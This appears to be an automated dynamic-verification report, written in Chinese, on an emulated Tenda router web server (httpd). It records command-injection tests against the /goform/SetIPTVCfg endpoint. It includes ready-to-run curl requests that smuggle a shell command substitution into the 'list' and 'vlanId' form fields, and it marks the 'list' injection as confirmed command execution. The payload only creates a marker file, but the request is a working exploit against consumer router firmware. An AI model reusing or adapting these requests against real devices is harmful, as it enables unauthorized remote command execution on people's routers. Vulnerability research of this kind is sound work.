# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac15-rootfs/bin/httpd-ac18`
- 架构 / 运行时：armel / chroot+qemu-arm
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 0 · `formSetIptv` → doSystemCmd[ci]

- 结论：**动态确认（命令执行）**
- 源：sub_2BA8C(list) · via `a1` · 端点 `/goform/SetIPTVCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `list` = `x'$(touch /tmp…（32B）` | 命令已执行 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetIPTVCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "list=x%27%24%28touch%20/tmp/tenda_dyn_proof%29%27"
```

## 链 1 · `formSetIptv` → doSystemCmd[ci]

- 结论：**未打出崩溃**
- 源：sub_2BA8C(vlanId) · via `a2` · 端点 `/goform/SetIPTVCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `vlanId` = `x'$(touch /tmp…（32B）` | 未崩溃 |  |
| `vlanId` = `x''touch /tmp/…（31B）` | 未崩溃 |  |
| `vlanId` = `x'
touch /tmp/…（31B）` | 未崩溃 |  |
| `vlanId` = `x'
touch /tmp/…（30B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetIPTVCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "vlanId=x%27%24%28touch%20/tmp/tenda_dyn_proof%29%27"
```

